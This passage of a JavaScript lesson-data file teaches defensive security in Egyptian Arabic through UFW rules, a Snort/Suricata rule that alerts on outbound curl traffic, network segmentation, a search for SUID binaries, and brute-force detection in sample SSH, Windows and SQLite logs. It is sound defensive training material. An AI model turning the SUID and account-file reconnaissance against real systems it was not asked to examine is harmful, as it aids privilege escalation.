          'الأول اتأكد هل UFW متثبت وشغال ولا متوقف، وشوف إيه القواعد الحالية.',
        command: `sudo ufw status verbose`,
        expectedOutput: `Status: inactive`,
        explanation:
          'لازم دايمًا تقرأ الحالة قبل ما تغيّر. لو طلع active هيظهر لك جدول كل القواعد المسموحة والممنوعة.',
      },
      {
        title: 'حط السياسة الأساسية: امنع الدخول واسمح بالخروج',
        instruction:
          'طبّق مبدأ Default Deny على أي اتصال داخل لجهازك، وبعدها اسمح بمنفذ SSH قبل التفعيل!',
        command: `sudo ufw default deny incoming
sudo ufw default allow outgoing
sudo ufw allow 22/tcp`,
        expectedOutput: `Default incoming policy changed to 'deny'
Rules updated`,
        explanation:
          'الترتيب هنا حياة أو موت على السيرفرات البعيدة: لازم تضيف ufw allow 22/tcp قبل ما تشغل ufw enable عشان متطردش نفسك برّه جلسة SSH.',
      },
      {
        title: 'فعّل الجدار الناري وراجع القواعد بالأرقام',
        instruction:
          'شغّل التفعيل وافحص الترتيب المرقّم للقواعد عشان تقدر تمسح أي قاعدة غلط برقمها بعدين.',
        command: `sudo ufw enable
sudo ufw status numbered`,
        expectedOutput: `Status: active
     To                         Action      From
     --                         ------      ----
[ 1] 22/tcp                     ALLOW IN    Anywhere`,
        explanation:
          'لو احتجت تمسح قاعدة بعد كده بتستخدم sudo ufw delete 1. وفي السيرفرات الحقيقية الأفضل تحصر منفذ 22 على IP مكتبك أو VPN فقط بدل Anywhere.',
      },
    ],
    commonMistake:
      'تشغيل ufw enable قبل السماح بـ SSH على سيرفر سحابي، أو فتح منفذ قاعدة بيانات 3306 / 5432 لـ Anywhere (0.0.0.0/0).',
  },
  'm5-l2': {
    goal: 'هتتعلم تقرأ قاعدة كشف IDS (بصيغة Snort/Suricata) حتة بحتة وتفهم كل كلمة فيها بتقول إيه عشان تكتب قواعد رصد حقيقية.',
    whereToPractice: 'مراجعة عملية لقاعدة Snort/Suricata الحقيقية (أو تجربتها لاحقًا داخل بيئة Suricata على Ubuntu).',
    steps: [
      {
        title: 'اقرأ جزء الرأس (Rule Header) في قاعدة كشف',
        instruction:
          'القاعدة التالية بتكشف محاولة جلب ملفات مشبوهة باستخدام أداة curl على شبكة داخلية:',
        command: `alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"Suspicious curl User-Agent"; http.user_agent; content:"curl/"; sid:1000001; rev:1;)`,
        expectedOutput: `Action: alert | Proto: http | Source: $HOME_NET any | Dest: $EXTERNAL_NET any`,
        explanation:
          'كلمة alert بتقول "طلع تنبيه بس متقطعش الاتصال" (IDS). لو كانت drop تبقى (IPS) وهتوقف الحزمة فورًا. الاتجاه -> معناه من شبكتنا الداخلية للإنترنت الخارجي.',
      },
      {
        title: 'افهم شروط المطابقة (Rule Options) بين الأقواس',
        instruction:
          'بص على كل جزء مفصول بفاصلة منقوطة (;) جوه القوسين:',
        command: `msg:"Suspicious curl User-Agent";  # نص التنبيه اللي هيظهر للمحلل
http.user_agent; content:"curl/";  # دور جوه الهيدر User-Agent على curl/
sid:1000001;                       # رقم تعريفي فريد للقاعدة
rev:1;                             # رقم الإصدار (Revision)`,
        expectedOutput: `تنبيه واضح في سجل eve.json لما أي جهاز داخلي يعمل curl خارجي.`,
        explanation:
          'فهمك لشكل القاعدة بيخليك تعدّل القواعد الجاهزة وتقلل False Positives (مثلاً تستثني سيرفر التحديثات اللي فعلًا بيستخدم curl بشكل طبيعي).',
      },
      {
        title: 'ميّز أين تضع IDS مقابل IPS مقابل WAF',
        instruction:
          'قبل ما تقرر نوع الأداة، جاوب على سؤال واحد: بتفحص حركة شبكة عامة ولا طلبات HTTP/HTTPS لموقع ويب؟',
        command: `نسخة SPAN/Mirror من السويتش -> IDS (مراقبة فقط بلا تعطيل)
على مدخل الشبكة Inline        -> IPS (حجب فوري للتهديد المعروف)
قدام موقع الويب / API         -> WAF (بيفهم SQLi / XSS / Cookies)`,
        expectedOutput: `خريطة تموضع دقيقة لكل طبقة دفاعية.`,
        explanation:
          'WAF بيفهم تفاصيل HTTP وJSON فبيوقف هجوم XSS أو SQLi اللي الجدار الناري العادي مش بياخد باله منه لأنه جاي على منفذ 443 المسموح.',
      },
    ],
    commonMistake:
      'تشغيل IPS أو WAF بوضع Blocking فجأة في الإنتاج قبل فترة مراقبة (Alert/Detection Mode) لقياس False Positives، فتعطل طلبات عملاء حقيقيين.',
  },
  'm5-l3': {
    goal: 'هتتعلم ترسم مسار الحزم من جهازك لحد موقع على الإنترنت وتفحص تقسيم الشبكات والـ VPN على نظامك.',
    whereToPractice: 'Terminal على Ubuntu / WSL أو Command Prompt على Windows.',
    steps: [
      {
        title: 'تتبّع القفزات (Hops) اللي بتعدي فيها حزمتك',
        instruction:
          'شغّل traceroute (أو tracert على Windows) عشان تشوف إزاي البيانات بتطلع من شبكتك المحلية إلى بوابة المزود ثم الإنترنت.',
        command: `traceroute -m 8 1.1.1.1
# على Windows:
# tracert -h 8 1.1.1.1`,
        expectedOutput: `1  192.168.1.1   1.2 ms   (الراوتر المحلي)
2  10.x.x.x      12.4 ms  (شبكة مزود الإنترنت)
...
8  1.1.1.1       25.1 ms`,
        explanation:
          'السطر الأول دايمًا بوابه شبكتك المحلية. لو كان فيه VPN شغال هتلاقي البيانات بتعدي من نفق مشفر ومخفي (Tunnel Interface) قبل الخروج للإنترنت العام.',
      },
      {
        title: 'اعرف قاعدة عزل DMZ الصح',
        instruction:
          'اعمل مراجعة سريعة على القواعد الثلاثة اللي لازم تتحقق في أي شبكة فيها سيرفر ويب عام وقاعدة بيانات داخلية:',
        command: `Internet -> DMZ (Web Server):      ALLOW TCP 443 فقط
DMZ      -> Internal (Database): ALLOW TCP 5432 من Web IP فقط
Internet -> Internal Network:    DENY ALL`,
        expectedOutput: `عزل يمنع المهاجم من القفز مباشرة لقاعدة البيانات أو أجهزة الموظفين.`,
        explanation:
          'حتى لو موقع الويب اتخترق في منطقة DMZ، المهاجم مش هيلاقي مسار مفتوح لأجهزة الموظفين أو السيرفرات المالية داخل LAN.',
      },
      {
        title: 'اختبر مفهوم VLAN Isolation',
        instruction:
          'في أي شركة أو مدرسة، اكتب خطة فصل 3 شبكات VLAN منفصلة (أرقام معرّفات مستقلة) بدون Routing مباشر بين الضيوف والإدارة:',
        command: `VLAN 10: Staff/Admin  (10.10.10.0/24)
VLAN 20: Students     (10.10.20.0/24)
VLAN 30: Guest Wi-Fi  (10.10.30.0/24) -> Internet only`,
        expectedOutput: `منع انتشار البرمجيات الدودية أو هجمات ARP من شبكة الضيوف للأجهزة الحساسة.`,
        explanation:
          'الفصل عبر VLANs بيقلل نطاق البث (Broadcast Domain) وبيمنع أي جهاز ملوث في شبكة الضيوف من فحص شبكة الإدارة.',
      },
    ],
    commonMistake:
      'ربط السيرفرات الحساسة مع أجهزة الضيوف على نفس Subnet/VLAN واحد بدون عزل، فيقدر أي زائر ينفذ ARP Spoofing أو يفحص كل الأجهزة الداخلية.',
  },
  'm6-l1': {
    goal: 'هتتعلم تتحرك جوه نظام ملفات Linux بثقة، تفتح الملفات الحساسة زي /etc/passwd، وتفهم الفرق بين حسابك العادي وحساب root.',
    whereToPractice: 'Terminal على Ubuntu / WSL (Ctrl+Alt+T).',
    steps: [
      {
        title: 'اعرف مكانك الحالي واستعرض ملفات المجلد',
        instruction:
          'اكتب التلات أوامر دول بالترتيب وشوف الفرق بين ls و ls -la.',
        command: `pwd
whoami
ls -la ~`,
        expectedOutput: `/home/ahmed
ahmed
drwxr-xr-x 5 ahmed ahmed 4096 ... .bashrc`,
        explanation:
          'pwd بيقولك إنت واقف في أنهي مسار، whoami بيعرض المستخدم الحالي، و ls -la بيعرض كل الملفات بما فيها المخفية (اللي أولها نقطة .) مع صلاحياتها وحجمها.',
      },
      {
        title: 'ادخل المسارات الحساسة واقرأ قائمة المستخدمين',
        instruction:
          'تصفّح أهم 5 مستخدمين في /etc/passwd (ده مسموح قراءته لكل الناس لأنه مفيهوش كلمات سر) وتدرّب على قراءة الأعمدة المفصولة بنقطتين.',
        command: `head -n 5 /etc/passwd`,
        expectedOutput: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin`,
        explanation:
          'العمود الأول اسم المستخدم، حرف x معناه الباسورد المشفر موجود في /etc/shadow المحمي، رقم UID 0 دايمًا لـ root، وآخر عمود نوع الـ Shell (لاحظ nologin للحسابات الخدمية عشان محدش يسجل دخول بيها).',
      },
      {
        title: 'افهم متى تستخدم sudo وليه تتجنب الدخول بـ root',
        instruction:
          'بدل ما تفتح جلسة root دايمة، نفّذ الأمر الواحد بس اللي محتاج صلاحية بـ sudo. جرّب الأمر الآمن ده عشان تشوف أوامر sudo المسموحة لك:',
        command: `sudo -l`,
        expectedOutput: `User ahmed may run the following commands on host:
    (ALL : ALL) ALL`,
        explanation:
          'مبدأ Least Privilege: لو دخلت بـ root طول الوقت أي غلطة إملائية أو سكربت ضار ممكن يمسح النظام كله. و sudo -l من أول الأوامر اللي أي محلل أو مختبر اختراق بيشغّلها لمراجعة الصلاحيات.',
      },
    ],
    commonMistake:
      'إنك تشغّل كل أوامرك اليومية بـ sudo أو تسجيل الدخول بـ root، أو تفكر إن /etc/passwd يحتوي على كلمات المرور الفعلية (الكلمات المشفرة في /etc/shadow).',
  },
  'm6-l2': {
    goal: 'هتتعلم تحسب صلاحيات Linux بالأرقام (Octal)، تقفل ملف سري، وتبحث عن ملفات SUID الخطرة على النظام.',
    whereToPractice: 'Terminal على Ubuntu / WSL.',
    steps: [
      {
        title: 'أنشئ ملف تدريب واقرأ الصلاحيات الحالية',
        instruction:
          'اعمل ملف سري تجريبي وحط فيه قيمة، وبعدها اعرض صلاحياته.',
        command: `mkdir -p ~/perm-lab && cd ~/perm-lab
echo "DB_PASS=secret_demo" > app.env
ls -l app.env`,
        expectedOutput: `-rw-r--r-- 1 ahmed ahmed 20 ... app.env`,
        explanation:
          'كل خانة لها 3 حروف: المالك (rw-)، المجموعة (r--)، الباقي (r--). القيمة r=4 و w=2 و x=1. يعني rw-r--r-- تساوي 644 (الكل يقرأه!).',
      },
      {
        title: 'اقفل الملف بـ chmod 600 وشوف التغيير',
        instruction:
          'ممنوع أي حد تاني على السيرفر يقرأ ملف مفاتيح أو كلمات مرور. طبّق 600 (4+2 للمالك، صفر للباقي) وراجع.',
        command: `chmod 600 app.env
ls -l app.env`,
        expectedOutput: `-rw------- 1 ahmed ahmed 20 ... app.env`,
        explanation:
          'أبدًا متكتبش chmod 777 لحل خطأ Permission denied؛ لأن 777 بتسمح لأي مستخدم أو برنامج يقرأ الملف ويعدله ويشغله!',
      },
      {
        title: 'ابحث عن ملفات SUID على جهازك',
        instruction:
          'ملفات SUID بتشتغل بصلاحيات مالكها (غالبًا root) لما أي مستخدم يشغلها. اعرضها باستخدام find وتعلّم تتجاهل رسائل الخطأ بـ 2>/dev/null.',
        command: `find /usr/bin -perm -4000 -type f 2>/dev/null | head -n 10`,
        expectedOutput: `/usr/bin/passwd
/usr/bin/sudo
/usr/bin/su`,
        explanation:
          'البرامج دي طبيعي يكون عليها SUID (مثل passwd لتغيير كلمة سرك)، لكن لو ظهر برنامج غريب أو محرر نصوص زي vim/python عليه SUID تبقى ثغرة تصعيد صلاحيات (Privilege Escalation).',
      },
    ],
    commonMistake:
      'حل مشاكل الصلاحيات بكتابة chmod 777 على الملفات أو المجلدات؛ الصح تحدد أقل صلاحية مطلوبة (600 للمفاتيح، 644 للملفات العامة، 755 للمجلدات والسكربتات).',
  },
  'm6-l3': {
    goal: 'هتتعلم تبني Pipeline حقيقي بأوامر grep و awk و sort و uniq عشان تصطاد هجوم Brute Force من ملف Logs في ثانية واحدة.',
    whereToPractice: 'Terminal على Ubuntu / WSL.',
    steps: [
      {
        title: 'اعمل ملف Log تجريبي يحاكي هجوم Brute Force',
        instruction:
          'بدل ما تستنى هجوم حقيقي، أنشئ ملف auth_demo.log فيه محاولات دخول فاشلة وناجحة.',
        command: `cat << 'EOF' > ~/auth_demo.log
Dec 23 10:01:01 srv sshd[101]: Failed password for invalid user admin from 203.0.113.9 port 51200 ssh2
Dec 23 10:01:02 srv sshd[101]: Failed password for invalid user root from 203.0.113.9 port 51201 ssh2
Dec 23 10:01:03 srv sshd[101]: Failed password for invalid user test from 203.0.113.9 port 51202 ssh2
Dec 23 10:01:04 srv sshd[101]: Failed password for ahmed from 198.51.100.4 port 44100 ssh2
Dec 23 10:02:10 srv sshd[105]: Accepted publickey for ahmed from 198.51.100.4 port 44110 ssh2
EOF`,
        expectedOutput: `(ينشئ الملف ~/auth_demo.log من 5 أسطر)`,
        explanation:
          'دي نفس الصيغة الحقيقية لسجل /var/log/auth.log على سيرفرات Ubuntu الحقيقية.',
      },
      {
        title: 'صفّي المحاولات الفاشلة بس بـ grep',
        instruction:
          'استخرج السطور اللي فيها Failed password فقط.',
        command: `grep "Failed password" ~/auth_demo.log`,
        expectedOutput: `4 أسطر كلها فيها كلمة Failed password`,
        explanation:
          'أول خطوة في تحليل السجلات دايمًا هي التخلص من الضوضاء وتثبيت الحدث اللي بتدور عليه.',
      },
      {
        title: 'اعرف مين أكتر عنوان IP بيهاجمك بـ Pipeline كامل',
        instruction:
          'ابعت الناتج عبر علامة | (Pipe) لـ grep ثم sort ثم uniq -c ثم sort -nr.',
        command: `grep "Failed password" ~/auth_demo.log | grep -oE '[0-9]{1,3}(\\.[0-9]{1,3}){3}' | sort | uniq -c | sort -nr`,
        expectedOutput: `      3 203.0.113.9
      1 198.51.100.4`,
        explanation:
          'أمر grep -oE طلع عناوين IP فقط، و sort رتبهم جنب بعض (شرط أساسي قبل uniq)، و uniq -c عدّ التكرار، و sort -nr رتب الأكبر فوق. كده مسكت المهاجم (203.0.113.9) في سطر واحد!',
      },
      {
        title: 'طبق 3 إعدادات أساسية لتأمين SSH',
        instruction:
          'على سيرفر حقيقي (بعد ما تتأكد إن مفتاح SSH Key بتاعك شغال)، افتح /etc/ssh/sshd_config واتأكد من التلات قيم دول:',
        command: `PermitRootLogin no
PasswordAuthentication no
AllowUsers ahmed`,
        expectedOutput: `إيقاف تسجيل الدخول بـ root وبكلمات المرور نهائيًا والاعتماد على مفاتيح SSH فقط.`,
        explanation:
          'دايمًا اختبر sshd -t للتأكد من خلو الملف من أخطاء كتابية قبل عمل reload، وخلي جلسة SSH قديمة مفتوحة احتياطي.',
      },
    ],
    commonMistake:
      'استخدام uniq -c من غير sort قبلها — uniq بيعدّ السطور المتكررة المتجاورة فقط فهيدي أرقام غلط لو مرتبتش الأول!',
  },
  'm7-l1': {
    goal: 'هتتعلم تفتح Windows Event Viewer وتطلع محاولات تسجيل الدخول الفاشلة (Event ID 4625) بالواجهة الرسومية وبأمر PowerShell سريع.',
    whereToPractice: 'جهاز Windows (افتح قائمة Start).',
    steps: [
      {
        title: 'افتح Event Viewer وتصفح Security Log',
        instruction:
          'اضغط Win+X ← اختار Event Viewer ← من القائمة اليسار افتح Windows Logs ← اضغط Security. (ممكن تحتاج فتحه Run as administrator).',
        command: `Win+X -> Event Viewer -> Windows Logs -> Security`,
        expectedOutput: `قائمة بالأحداث الأمنية، كل سطر فيه Level و Date and Time و Source و Event ID.`,
        explanation:
          'سجل Security هو الصندوق الأسود لحوادث الهوية على Windows. متنساش إن آلاف الأحداث بتتسجل، فبتحتاج تفلترها برقم الحدث.',
      },
      {
        title: 'فلتر برقم Event ID 4625 (فشل تسجيل الدخول)',
        instruction:
          'من اليمين اضغط Filter Current Log… ← اكتب 4625 في خانة <All Event IDs> ← اضغط OK. وللبحث عن نجاح الدخول استخدم 4624، وإنشاء مستخدم جديد 4720.',
        command: `4625 = Failed Logon   |   4624 = Successful Logon
4720 = User Created   |   4688 = Process Created`,
        expectedOutput: `عرض أحداث فشل تسجيل الدخول فقط مع اسم الحساب وعنوان IP ومقدار Logon Type.`,
        explanation:
          'لو شفت عشرات الأحداث 4625 خلال دقيقة من نفس IP، ده مؤشر قوي على هجوم Password Spraying أو Brute Force.',
      },
      {
        title: 'استخرج آخر 5 محاولات فاشلة بـ PowerShell',
        instruction:
          'افتح PowerShell كمسؤول ونفّذ الأمر ده بدل التصفح اليدوي البطيء.',
        command: `Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4625} -MaxEvents 5 | Select-Object TimeCreated, Id, Message`,
        expectedOutput: `جدول منظم بآخر 5 محاولات فاشلة وتوقيتها والتفاصيل.`,
        explanation:
          'FilterHashtable أسرع بكتير من Where-Object لأنه بيفلتر جوه محرك ويندوز قبل ما يجيب البيانات.',
      },
    ],
    commonMistake:
      'نسيان معنى Logon Type في Event 4624/4625: النوع 2 دخول مباشر من الكيبورد، النوع 3 عبر الشبكة/SMB، والنوع 10 دخول Remote Desktop (RDP).',
  },
  'm7-l2': {
    goal: 'هتتعلم تشغّل استعلام SQL حقيقي على جدول سجلات دخول (باستخدام SQLite المجاني أو python3 المدمج) لتتبع محاولات الفشل.',
    whereToPractice: 'Terminal على Ubuntu/WSL/Windows (باستخدام python3 الجاهز — من غير تثبيت أي قاعدة بيانات خارجية!).',
    steps: [
      {
        title: 'اعمل قاعدة بيانات SQLite تجريبية بـ 5 أحداث دخول',
        instruction:
          'شغّل السكربت القصير ده عشان يعمل ملف logs.db فيه جدول auth_logs جاهز للتجربة.',
        command: `python3 -c '
import sqlite3
con = sqlite3.connect("logs.db")
con.execute("CREATE TABLE IF NOT EXISTS auth_logs(ts TEXT, username TEXT, src_ip TEXT, status TEXT)")
con.execute("DELETE FROM auth_logs")
con.executemany("INSERT INTO auth_logs VALUES (?,?,?,?)", [
  ("2025-12-23 02:10", "admin", "203.0.113.9", "FAILED"),
  ("2025-12-23 02:11", "admin", "203.0.113.9", "FAILED"),
  ("2025-12-23 02:12", "admin", "203.0.113.9", "SUCCESS"),
  ("2025-12-23 09:05", "sara",  "10.0.0.15",   "SUCCESS"),
  ("2025-12-23 09:10", "omar",  "10.0.0.22",   "FAILED"),
])
con.commit()
print("logs.db ready")
'`,
        expectedOutput: `logs.db ready`,
        explanation:
          'استخدمنا مكتبة sqlite3 المدمجة جوه Python عشان تطبّق SQL حقيقي فورًا من غير إعداد سيرفر معقد.',
      },
      {
        title: 'صفّي المحاولات الفاشلة على حساب admin',
        instruction:
          'شغّل استعلام SELECT مع WHERE و AND و ORDER BY عشان تجيب محاولات admin الفاشلة مرتبة زمنيًا.',
        command: `python3 -c '
import sqlite3
con = sqlite3.connect("logs.db")
q = "SELECT ts, username, src_ip FROM auth_logs WHERE status = ? AND username = ? ORDER BY ts DESC"
for row in con.execute(q, ("FAILED", "admin")):
    print(row)
'`,
        expectedOutput: `('2025-12-23 02:11', 'admin', '203.0.113.9')
('2025-12-23 02:10', 'admin', '203.0.113.9')`,
        explanation:
          'SELECT بيحدد الأعمدة المطلوبة، WHERE بيفلتر الشروط، ORDER BY DESC بيرتب الأحدث الأول. ولاحظ استخدام ? لمنع SQL Injection.',
      },
      {
        title: 'ابحث عن أي عنوان IP خارج الشبكة الداخلية بـ NOT LIKE',
        instruction:
          'اعرض كل عمليات الدخول اللي مجاتش من شبكة الشركة الداخلية (10.%).',
        command: `python3 -c '
import sqlite3
con = sqlite3.connect("logs.db")
q = "SELECT ts, username, src_ip, status FROM auth_logs WHERE src_ip NOT LIKE ?"
for row in con.execute(q, ("10.%",)):
    print(row)
'`,
        expectedOutput: `('2025-12-23 02:10', 'admin', '203.0.113.9', 'FAILED')
('2025-12-23 02:11', 'admin', '203.0.113.9', 'FAILED')
('2025-12-23 02:12', 'admin', '203.0.113.9', 'SUCCESS')`,
        explanation:
          'علامة % في LIKE تعني "أي عدد من الحروف". هنا اصتدنا دخول ناجح من IP خارجي بعد محاولتين فاشلتين مباشرة في الساعة 2 الفجر!',
      },
    ],
    commonMistake:
      'كتابة SELECT * على جداول السجلات الضخمة — في الشغل الحقيقي حدد الأعمدة المطلوبة بس واستخدم WHERE على نطاق زمني عشان الاستعلام ميبقاش بطيء جدًا.',
  },
  'm7-l3': {
    goal: 'هتتعلم تدمج جدول الأحداث مع جدول الموظفين بـ JOIN وتستخدم GROUP BY و HAVING عشان تطلع تنبيه تلقائي لأي IP عدّى عتبة الفشل.',
    whereToPractice: 'نفس Terminal وملف logs.db اللي عملته في الدرس اللي فات (m7-l2).',
    steps: [
      {
        title: 'أضف جدول بيانات الموظفين (Assets/Users)',
        instruction:
          'في SOC دايمًا بنحتاج نعرف هل الحساب اللي اتهاجم ده موظف عادي ولا مدير نظام (Admin). ضيف جدول users إلى logs.db.',
        command: `python3 -c '
import sqlite3
con = sqlite3.connect("logs.db")
con.execute("CREATE TABLE IF NOT EXISTS users(username TEXT PRIMARY KEY, dept TEXT, is_admin INTEGER)")
con.execute("DELETE FROM users")
con.executemany("INSERT INTO users VALUES (?,?,?)", [
  ("admin", "IT Security", 1),
  ("sara",  "Finance",     0),
  ("omar",  "Support",     0),
])
con.commit()
print("users table ready")
'`,
        expectedOutput: `users table ready`,
        explanation:
          'الربط بين السجلات الخام وجدول الأصول/المستخدمين اسمه Enrichment وهو اللي بيحول سجل عادي إلى تنبيه واضح الأولوية.',
      },
      {
        title: 'نفّذ GROUP BY و HAVING لكشف مصادر التخمين',
        instruction:
          'اجمع المحاولات الفاشلة حسب عنوان IP وهات فقط اللي عددهم >= 2.',
        command: `python3 -c '
import sqlite3
con = sqlite3.connect("logs.db")
q = """
SELECT src_ip, COUNT(*) AS fails
FROM auth_logs
WHERE status = "FAILED"
GROUP BY src_ip
HAVING fails >= 2
ORDER BY fails DESC
"""
for row in con.execute(q):
    print(row)
'`,
        expectedOutput: `('203.0.113.9', 2)`,
        explanation:
          'الفرق الجوهري: WHERE بتفلتر السطور قبل التجميع، أما HAVING فبتفلتر المجموعات بعد COUNT(*).',
      },
      {
        title: 'اربط الأحداث بجدول الموظفين باستخدام INNER JOIN',
        instruction:
          'اطلع كل دخول ناجح ومعاه قسم المستخدم وصلاحيته عشان تفرز أولوية التحقيق.',
        command: `python3 -c '
import sqlite3
con = sqlite3.connect("logs.db")
q = """
SELECT a.ts, a.username, u.dept, u.is_admin, a.src_ip
FROM auth_logs a
INNER JOIN users u ON a.username = u.username
WHERE a.status = "SUCCESS"
"""
for row in con.execute(q):
    print(row)
'`,
        expectedOutput: `('2025-12-23 02:12', 'admin', 'IT Security', 1, '203.0.113.9')
('2025-12-23 09:05', 'sara', 'Finance', 0, '10.0.0.15')`,
        explanation:
          'كده في استعلام واحد عرفت إن 203.0.113.9 دخل بحساب is_admin = 1 (خطورة حرجة تستلزم احتواء فوري!).',
      },
    ],
    commonMistake:
      'وضع شرط COUNT(*) >= 2 جوه WHERE بدل HAVING — ده بيطلع خطأ Syntax لأن الحساب التجميعي بيحصل بعد تصفية السطور.',
  },
};
